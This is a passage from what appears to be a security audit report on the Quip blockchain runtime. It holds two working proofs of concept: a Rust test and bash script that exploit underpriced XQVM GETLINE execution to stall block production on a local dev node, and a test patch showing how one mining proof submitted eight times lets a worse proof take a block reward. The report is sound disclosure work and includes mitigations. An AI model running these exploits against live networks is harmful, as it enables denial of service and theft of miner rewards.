+    dispatch::{DispatchClass, GetDispatchInfo},
+    BoundedVec,
+};
+use quip_protocol_runtime::{
+    configs, native_tx_extension, Address, Runtime, RuntimeCall, RuntimeGenesisConfig,
+    SignedPayload, System, UncheckedExtrinsic,
+};
+use quip_transaction_crypto::{account_id_from_public, HybridPair, HybridTxSignature};
+use sp_core::Pair as _;
+use sp_runtime::{
+    generic,
+    traits::{Hash as _, TransactionExtension as _},
+    BuildStorage,
+};
+use std::fmt::Write as _;
+
+// xqvm 0.4.0 opcodes (opcodes.yaml).
+const LIDX: u8 = 0x05;
+const NEXT: u8 = 0x07;
+const RANGE: u8 = 0x08;
+const LOAD: u8 = 0x0A;
+const POP: u8 = 0x10;
+const COPY: u8 = 0x1C;
+const MUL: u8 = 0x22;
+const MOD: u8 = 0x24;
+const BQMX: u8 = 0x40;
+const GETLINE: u8 = 0x60;
+const SETLINE: u8 = 0x61;
+const HALT: u8 = 0xFF;
+
+fn push(code: &mut Vec<u8>, v: i64) {
+    let w = (1usize..=8)
+        .find(|w| {
+            let half = 1i128 << (8 * w - 1);
+            (v as i128) >= -half && (v as i128) < half
+        })
+        .unwrap();
+    code.push(0x10 + w as u8); // PUSH1 = 0x11 .. PUSH8 = 0x18
+    code.extend_from_slice(&v.to_be_bytes()[8 - w..]);
+}
+
+fn crc32(data: &[u8]) -> u32 {
+    let mut crc = 0xFFFF_FFFFu32;
+    for &b in data {
+        crc ^= u32::from(b);
+        for _ in 0..8 {
+            crc = if crc & 1 != 0 { (crc >> 1) ^ 0xEDB8_8320 } else { crc >> 1 };
+        }
+    }
+    !crc
+}
+
+/// XQBC container: magic, version 1, slot counts, code length, CRC-32, code.
+fn container(code: &[u8]) -> Vec<u8> {
+    let mut out = b"XQBC".to_vec();
+    out.extend_from_slice(&[1, 0, 0]);
+    out.extend_from_slice(&(code.len() as u32).to_be_bytes());
+    out.extend_from_slice(&crc32(code).to_be_bytes());
+    out.extend_from_slice(code);
+    out
+}
+
+fn pow_mod(mut b: u64, mut e: u64, m: u64) -> u64 {
+    let mut r = 1u64;
+    b %= m;
+    while e > 0 {
+        if e & 1 == 1 {
+            r = r * b % m;
+        }
+        b = b * b % m;
+        e >>= 1;
+    }
+    r
+}
+
+/// A large primitive root of the prime `n`, so x -> a*x mod n walks all of
+/// 1..n-1 in one cycle with no locality between consecutive keys.
+fn primitive_root(n: u64) -> u64 {
+    assert!((2..).take_while(|d| d * d <= n).all(|d| n % d != 0), "n must be prime");
+    let mut factors = Vec::new();
+    let (mut m, mut d) = (n - 1, 2);
+    while d * d <= m {
+        if m % d == 0 {
+            factors.push(d);
+            while m % d == 0 {
+                m /= d;
+            }
+        }
+        d += 1;
+    }
+    if m > 1 {
+        factors.push(m);
+    }
+    (n / 3..n)
+        .find(|&g| factors.iter().all(|&q| pow_mod(g, (n - 1) / q, n) != 1))
+        .unwrap()
+}
+
+/// BQMX an n-variable model, set linear[i] = a*i mod n for every i (each
+/// SETLINE is charged 32 bytes and 13 extra steps), then run an unbounded
+/// loop of 8,000 chained GETLINEs. Each GETLINE pops x and pushes
+/// linear[x] = a*x mod n, the next key: one scattered BTreeMap lookup per
+/// charged step. It runs until the step limit stops it.
+fn chain_program(n: u64) -> Vec<u8> {
+    let a = primitive_root(n);
+    let mut c = Vec::new();
+    push(&mut c, n as i64);
+    c.extend_from_slice(&[BQMX, 0]);
+    push(&mut c, 0);
+    push(&mut c, n as i64);
+    c.push(RANGE);
+    c.extend_from_slice(&[LIDX, 1, LOAD, 1, COPY]);
+    push(&mut c, a as i64);
+    c.push(MUL);
+    push(&mut c, n as i64);
+    c.extend_from_slice(&[MOD, SETLINE, 0, NEXT]);
+    push(&mut c, 1);
+    push(&mut c, 0);
+    push(&mut c, 1i64 << 40);
+    c.push(RANGE);
+    for _ in 0..8_000 {
+        c.extend_from_slice(&[GETLINE, 0]);
+    }
+    c.extend_from_slice(&[NEXT, POP, HALT]);
+    container(&c)
+}
+
+/// The `execute_step` benchmark program shape, unbounded.
+fn next_program() -> Vec<u8> {
+    let mut c = Vec::new();
+    push(&mut c, 0);
+    push(&mut c, 1i64 << 40);
+    c.extend_from_slice(&[RANGE, NEXT, HALT]);
+    container(&c)
+}
+
+fn program(name: &str) -> Vec<u8> {
+    match name.strip_prefix("chain") {
+        Some(n) => chain_program(n.parse().unwrap()),
+        None if name == "next" => next_program(),
+        None => panic!("unknown program {name}"),
+    }
+}
+
+fn exec_call(prog: &str, steps: u64) -> RuntimeCall {
+    pallet_xqvm::Call::<Runtime>::execute {
+        program_hash: <Runtime as frame_system::Config>::Hashing::hash(&program(prog)),
+        calldata: BoundedVec::default(),
+        output_slots: 0,
+        step_limit: steps,
+    }
+    .into()
+}
+
+fn hex(b: &[u8]) -> String {
+    b.iter().fold(String::from("0x"), |mut s, x| {
+        write!(s, "{x:02x}").unwrap();
+        s
+    })
+}
+
+#[test]
+#[ignore]
+fn poc_xqvm_getline_generate() {
+    let env = |k: &str| std::env::var(k).unwrap_or_default();
+    let (out, plan) = (env("POC_OUT"), env("POC_PLAN"));
+    let nonce0: u32 = env("POC_NONCE0").parse().unwrap_or(0);
+    let tip: u128 = env("POC_TIP").parse().unwrap_or(0);
+    let g = env("POC_GENESIS");
+    let genesis = sp_core::H256::from_slice(
+        &(0..32).map(|i| u8::from_str_radix(&g[2 + 2 * i..4 + 2 * i], 16).unwrap()).collect::<Vec<_>>(),
+    );
+    std::fs::create_dir_all(&out).unwrap();
+
+    let mut ext =
+        sp_io::TestExternalities::new(RuntimeGenesisConfig::default().build_storage().unwrap());
+    ext.execute_with(|| {
+        System::set_block_number(1);
+        // CheckGenesis and CheckEra sign over the running chain's genesis hash.
+        frame_system::BlockHash::<Runtime>::insert(0u32, genesis);
+
+        let normal = <Runtime as frame_system::Config>::BlockWeights::get()
+            .get(DispatchClass::Normal)
+            .clone();
+        let normal_max = normal.max_total.unwrap().ref_time();
+        let wps = configs::XqvmWeightPerStep::get().ref_time();
+        let call_w = |s: u64| exec_call("next", s).get_dispatch_info().total_weight().ref_time();
+        let ext_w = native_tx_extension(generic::Era::Immortal, 0, 0)
+            .weight(&exec_call("next", 1))
+            .ref_time();
+        let per_tx = |s: u64| call_w(s) + ext_w + normal.base_extrinsic.ref_time();
+        let mut pair = configs::MaxStepLimit::get();
+        while 2 * per_tx(pair) > normal_max {
+            pair -= 1;
+        }
+        println!(
+            "RUNTIME weight_per_step_ps={wps} max_step_limit={} normal_class_cap_ps={normal_max} pair_steps={pair} pair_call_weight_ps={}",
+            configs::MaxStepLimit::get(),
+            call_w(pair)
+        );
+        let steps = |s: &str| -> u64 {
+            if let Some(c) = s.strip_prefix("fill") {
+                let c: u64 = c.parse().unwrap();
+                return (normal_max - 2 * per_tx(c) - per_tx(0)) / wps;
+            }
+            if s == "pair" { pair } else { s.parse().unwrap() }
+        };
+
+        let alice = HybridPair::from_string("//Alice", None).unwrap();
+        let who = account_id_from_public(&alice.public());
+        let mut lines = String::new();
+        for (i, spec) in plan.split(',').enumerate() {
+            let p: Vec<&str> = spec.split(':').collect();
+            let call: RuntimeCall = match p[0] {
+                "store" => pallet_xqvm::Call::<Runtime>::store_program {
+                    bytecode: program(p[1]).try_into().unwrap(),
+                }
+                .into(),
+                "exec" => exec_call(p[1], steps(p[2])),
+                other => panic!("bad plan item {other}"),
+            };
+            let w = call.get_dispatch_info().total_weight().ref_time();
+            let nonce = nonce0 + i as u32;
+            let tx_ext = native_tx_extension(generic::Era::Immortal, nonce, tip);
+            let payload = SignedPayload::new(call.clone(), tx_ext.clone()).unwrap();
+            let sig = payload.using_encoded(|e| HybridTxSignature::sign(&alice, e));
+            let xt: UncheckedExtrinsic =
+                generic::UncheckedExtrinsic::new_signed(call, Address::Id(who.clone()), sig, tx_ext)
+                    .into();
+            writeln!(lines, "{nonce} {spec} {w} {}", hex(&xt.encode())).unwrap();
+        }
+        std::fs::write(format!("{out}/txs.txt"), lines).unwrap();
+    });
+}
diff --git a/scripts/poc-xqvm-getline.sh b/scripts/poc-xqvm-getline.sh
new file mode 100755
index 0000000..9e34525
--- /dev/null
+++ b/scripts/poc-xqvm-getline.sh
@@ -0,0 +1,69 @@
+#!/usr/bin/env bash
+# PoC: one block's Normal weight cap (1.5 s) buys about 5x that in real execution
+# through XQVM GETLINE, so --dev block production loses every other slot.
+#
+# Usage: scripts/poc-xqvm-getline.sh   (from the repo root; needs curl)
+# Uses target/release/quip-network-node (built if missing; override with QUIP_NODE_BINARY).
+# The node must be built from this tree so the signed spec_version matches.
+set -euo pipefail
+cd "$(dirname "$0")/.."
+
+NODE="${QUIP_NODE_BINARY:-target/release/quip-network-node}"
+[[ -x "$NODE" ]] || cargo build --release -p quip-network-node
+NGROUPS="${POC_GROUPS:-10}"
+WORK="$(mktemp -d)"
+LOG="$WORK/node.log"
+RPC=http://127.0.0.1:9944
+
+"$NODE" --dev --base-path "$WORK/db" --rpc-port 9944 --no-prometheus --no-telemetry \
+  -lslots=debug,babe=debug >"$LOG" 2>&1 &
+NODE_PID=$!
+trap 'kill $NODE_PID 2>/dev/null || true; wait $NODE_PID 2>/dev/null || true' EXIT
+
+rpc() { curl -s -H 'content-type: application/json' -d "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"$1\",\"params\":$2}" "$RPC"; }
+best() { printf '%d' "$(rpc chain_getHeader '[]' | sed -E 's/.*"number":"(0x[0-9a-f]+)".*/\1/')"; }
+submit() { sed -n "$1p" "$WORK/txs.txt" | while read -r _ _ _ xt; do rpc author_submitExtrinsic "[\"$xt\"]" >/dev/null; done; }
+# Proposal time (ms) of the first block after log line $1 that carries a transaction.
+proposal_ms() {
+  for _ in $(seq 1 40); do
+    local l
+    l="$(tail -n +"$1" "$LOG" | grep -m1 -E 'Prepared block for proposing at [0-9]+ \([0-9]+ ms\).*extrinsics_count: [2-9]' || true)"
+    if [[ -n "$l" ]]; then sed -E 's/.*\(([0-9]+) ms\).*/\1/' <<<"$l"; return; fi
+    sleep 1
+  done
+  echo "?"
+}
+
+until rpc system_health '[]' | grep -q result; do sleep 1; done
+GENESIS="$(rpc chain_getBlockHash '[0]' | sed -E 's/.*"result":"(0x[0-9a-f]+)".*/\1/')"
+
+# Nonces 0-2 store, 3-5 calibrate (one execute per block), the rest attack.
+# Each attack group fills one block's Normal class: a small filler first, then
+# two GETLINE chains of 19.5M steps (tuned so the first finishes before the
+# proposer's 3.5 s inclusion deadline and the second runs past the 4 s slot window).
+ATTACK="$(for _ in $(seq 1 "$NGROUPS"); do printf ',exec:next:fill19500000,exec:chain300007:19500000,exec:chain300007:19500000'; done)"
+PLAN="store:next,store:chain1009,store:chain300007,exec:next:pair,exec:chain1009:pair,exec:chain300007:pair${ATTACK}"
+POC_OUT="$WORK" POC_GENESIS="$GENESIS" POC_TIP=1000000 POC_PLAN="$PLAN" \
+  cargo test -q -p quip-protocol-runtime --test poc_xqvm_getline -- --ignored --nocapture 2>&1 | grep '^RUNTIME'
+
+submit 1,3
+sleep 13
+
+echo "== Calibration: one execute per block, each charged ~749 ms of weight =="
+for n in 4 5 6; do
+  mark="$(wc -l <"$LOG")"
+  submit "$n,$n"
+  echo "$(sed -n "${n}p" "$WORK/txs.txt" | cut -d' ' -f2): $(proposal_ms "$mark") ms real"
+  sleep 8
+done
+
+echo "== Attack: $NGROUPS blocks' worth, each block charged the full 1,500 ms Normal cap =="
+mark="$(wc -l <"$LOG")"
+b0="$(best)"
+t0="$(date +%s)"
+submit "7,\$"
+sleep $((NGROUPS * 12 + 12))
+b1="$(best)"
+slots=$((($(date +%s) - t0) / 6))
+echo "slots elapsed: $slots, blocks produced: $((b1 - b0)), proposals discarded: $(tail -n +"$mark" "$LOG" | grep -c 'Discarding proposal')"
+tail -n +"$mark" "$LOG" | grep -E 'Prepared block for proposing|Discarding proposal' | sed -E 's/.*(Prepared block for proposing at [0-9]+ \([0-9]+ ms\)).*/\1/; s/.*(Discarding proposal.*)/\1/' | head -12
```

<a id="w3-009"></a>

### W3-009: A miner can submit one proof 8 times to block a better proof and take its qblock reward

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `009-a-miner-can-submit-one-proof-8-times-to-block-a-better-proof.md` |

A miner can submit one proof 8 times to block a better proof and take its qblock reward

#### Summary

Each block accepts at most 8 mining proofs, and the best one wins the qblock reward. A miner can put the same proof into one transaction 8 times to use up every slot, so a better proof later in the same block is rejected without being checked and the worse proof is paid. The honest miner loses the reward, its fee and its work for that round.

#### Description

Each block accepts at most [8 mining proofs](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L631). Within a block, the lowest energy wins, because `submit_proof` only [replaces the stored best proof](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1138-1144) when the new energy is strictly lower. The pallet's own [test](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/tests.rs#L765-789) relies on this rule.

`submit_proof` [checks the 8-proof limit](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1052-1055) before it reads the proof. It then [increments the counter](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1146-1148) on every accepted call, even when the proof replaced nothing. Nothing records which miner or which proof has already been accepted in the block.

```rust
// pallets/quantum-pow/src/lib.rs:1138-1148 (submit_proof, commit 28e2436e)
let should_replace = match BlockBestProof::<T>::get() {
    Some(existing) => record.energy_milli < existing.energy_milli,
    None => true,
};
if should_replace { BlockBestProof::<T>::put(record); }
BlockProofCount::<T>::mutate(|count| { *count = count.saturating_add(1); }); // counts duplicates too
```

An identical proof passes validation every time. Its [nonce](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1085-1090) is a [hash](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/quantum-validation/src/ising.rs#L31-37) of the round seed, the miner and a salt. The round seed only [changes after a winning block](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L469-474).

So a registered miner can put the same valid proof into one `Utility::batch_all` 8 times. The batch fills all 8 slots, and any later proof in that block fails with `ProofLimitReached` before its energy is read. The failed transaction is still included in the block, so the honest miner also pays its fee.

[`on_finalize`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L631-642) then pays the stored proof from the Ising subnet pot. The payout does not check that the miner is still registered, so the attacker can [register](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L723-746) and [deregister](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L750-759) inside the same batch and get its 1 QUIP deposit back.

| Order in block N | Call                                                         | Proofs counted | Stored best proof       |
| ---------------- | ------------------------------------------------------------ | -------------- | ----------------------- |
| 1                | Attacker batch: register, submit proof P 8 times, deregister | 8              | Attacker (worse energy) |
| 2                | Honest miner submits better proof V                          | 8, V rejected  | Attacker (worse energy) |
| End of block     | Reward paid                                                  | reset          | Attacker paid           |

The next block rotates the round seed, so the better proof can never be resubmitted. The chain also records the worse proof as the qblock and adjusts difficulty from its energy.

The batch costs about 0.051 QUIP in fees on a 1024-node, 2048-edge topology with 5 solutions, against about 0.0066 QUIP for a single proof. Transaction priority scales with tip divided by weight, so the batch needs about 8 times the honest miner's tip, plus a few planck, to be ordered first. A pending proof is public and its energy can be computed from on-chain data, so the attacker only needs the batch when it would otherwise lose.

The attack needs two valid proofs in the same block, which at the 100-block round target happens roughly 0.7 times per day across the network. It applies once governance registers a mining topology.

#### Impact (Low)

A miner with a worse proof can take the qblock reward (1 QUIP by default, up to 100 QUIP if the council raises it) from a miner with a better proof in the same block, and the honest miner also loses its fee and its work for that round. No other funds are at risk, and the theft is limited to blocks where two proofs compete.

#### Mitigation

Accept at most one `submit_proof` per miner per block, for example with a bounded list of this block's submitters that is cleared in `on_initialize` and checked before the 8-proof limit. Deduplicating by proof hash is not enough, because one solved puzzle can be repackaged into byte-distinct proofs by reordering or trimming its solutions.

#### Proof of Concept

The patch below adds one test at the end of `pallets/quantum-pow/src/tests.rs`, using that file's existing helpers at commit [`28e2436e`](https://gitlab.com/quip.network/quip-validator/-/commit/28e2436e57f07057e56f25d62fb664d2714581d4), the latest `main`. The pallet mock uses the same 8-proof limit as the runtime.

It first shows that, without duplicates, the better proof wins. It then submits one proof 8 times (the same calls a single `batch_all` dispatches) and shows the better proof rejected, the worse proof paid from the pot after the attacker deregistered, and the better proof invalid in the next block.

The test passes at `28e2436e`: the honest proof (energy -2000) is rejected with `ProofLimitReached`, the attacker's worse proof (energy 2000) is paid 50 from the pot, and the honest proof is `InvalidNonce` in the next block. Apply it from the repository root with `git apply poc.patch`, then run with `cargo test -p pallet-quantum-pow --lib poc_duplicate_proof -- --nocapture`.

```diff
diff --git a/pallets/quantum-pow/src/tests.rs b/pallets/quantum-pow/src/tests.rs
index f37238e..319db45 100644
--- a/pallets/quantum-pow/src/tests.rs
+++ b/pallets/quantum-pow/src/tests.rs
@@ -3666,3 +3666,94 @@ fn target_proof_blocks_gates_decay() {
         );
     });
 }
+
+// PoC: one valid proof submitted 8 times exhausts `MaxProofsPerBlock`, so a
+// strictly better proof later in the same block is rejected unexamined and the
+// worse proof is paid. The 8 `submit_proof` calls below are the inner calls of
+// a single `Utility::batch_all` (register, 8x submit, deregister) dispatched
+// under one signed origin in one block.
+#[test]
+fn poc_duplicate_proof_exhausts_block_quota_and_steals_reward() {
+    let attacker: u64 = 1;
+    let honest: u64 = 2;
+
+    // Control: no duplicates. The strictly better proof wins the block.
+    let (worse_energy, better_energy) = new_test_ext().execute_with(|| {
+        assert_ok!(QuantumPow::register_miner(RuntimeOrigin::signed(attacker)));
+        assert_ok!(QuantumPow::register_miner(RuntimeOrigin::signed(honest)));
+        let (nodes, edges, topology_hash) = registered_topology();
+        set_difficulty_default(easy_difficulty());
+
+        let worse = proof_for(attacker, &nodes, &edges, topology_hash, &[3]);
+        let better = proof_for(honest, &nodes, &edges, topology_hash, &[0]);
+
+        assert_ok!(QuantumPow::submit_proof(RuntimeOrigin::signed(attacker), worse));
+        let worse_energy = BlockBestProof::<Test>::get().unwrap().energy_milli;
+        assert_ok!(QuantumPow::submit_proof(RuntimeOrigin::signed(honest), better));
+        let best = BlockBestProof::<Test>::get().unwrap();
+        assert_eq!(best.miner, honest);
+        let better_energy = best.energy_milli;
+        assert!(better_energy < worse_energy, "honest proof must be strictly better");
+
+        let n = System::block_number();
+        QuantumPow::on_finalize(n);
+        assert_eq!(QBlocks::<Test>::get(n).unwrap().miner, honest);
+        println!("[control] attacker energy {worse_energy}, honest energy {better_energy}: honest wins block {n}");
+        (worse_energy, better_energy)
+    });
+
+    // Attack: same miners, same round seed, same proofs.
+    new_test_ext().execute_with(|| {
+        assert_ok!(QuantumPow::register_miner(RuntimeOrigin::signed(honest)));
+        let (nodes, edges, topology_hash) = registered_topology();
+        set_difficulty_default(easy_difficulty());
+        let pot = EmissionController::pot(0);
+        let attacker_free_before = Balances::free_balance(attacker);
+        let pot_before = Balances::free_balance(pot);
+
+        // Inner calls of the attacker's single batch_all.
+        assert_ok!(QuantumPow::register_miner(RuntimeOrigin::signed(attacker)));
+        let worse = proof_for(attacker, &nodes, &edges, topology_hash, &[3]);
+        for i in 1..=8u32 {
+            assert_ok!(QuantumPow::submit_proof(RuntimeOrigin::signed(attacker), worse.clone()));
+            assert_eq!(BlockProofCount::<Test>::get(), i);
+        }
+        assert_ok!(QuantumPow::deregister_miner(RuntimeOrigin::signed(attacker)));
+        assert_eq!(BlockBestProof::<Test>::get().unwrap().miner, attacker);
+        println!("[attack] attacker submitted one proof 8x: BlockProofCount = {}", BlockProofCount::<Test>::get());
+
+        // The strictly better proof, later in the same block, is rejected
+        // before its nonce, energy or diversity is read.
+        let better = proof_for(honest, &nodes, &edges, topology_hash, &[0]);
+        assert_noop!(
+            QuantumPow::submit_proof(RuntimeOrigin::signed(honest), better.clone()),
+            crate::Error::<Test>::ProofLimitReached
+        );
+        println!("[attack] honest proof (energy {better_energy}) rejected: ProofLimitReached");
+
+        // Finalization pays the worse proof from the Ising pot, although the
+        // attacker already deregistered and recovered its deposit.
+        let n = System::block_number();
+        QuantumPow::on_finalize(n);
+        let qblock = QBlocks::<Test>::get(n).unwrap();
+        assert_eq!(qblock.miner, attacker);
+        assert_eq!(qblock.energy_milli, worse_energy);
+        let reward = <Test as crate::Config>::BlockReward::get();
+        assert_eq!(Balances::free_balance(attacker), attacker_free_before + reward);
+        assert_eq!(Balances::reserved_balance(attacker), 0);
+        assert_eq!(pot_before - Balances::free_balance(pot), reward);
+        assert!(Miners::<Test>::get(attacker).is_none());
+        println!(
+            "[attack] block {n} winner = attacker (energy {worse_energy} > honest {better_energy}); attacker +{reward} from pot, deposit refunded, no longer registered"
+        );
+
+        // Next block: the round seed rotates, so the honest proof is dead.
+        System::initialize(&(n + 1), &sp_core::H256::repeat_byte(0x42), &Default::default());
+        QuantumPow::on_initialize(n + 1);
+        assert_noop!(
+            QuantumPow::submit_proof(RuntimeOrigin::signed(honest), better),
+            crate::Error::<Test>::InvalidNonce
+        );
+        println!("[attack] block {}: honest proof now InvalidNonce (round closed)", n + 1);
+    });
+}
```
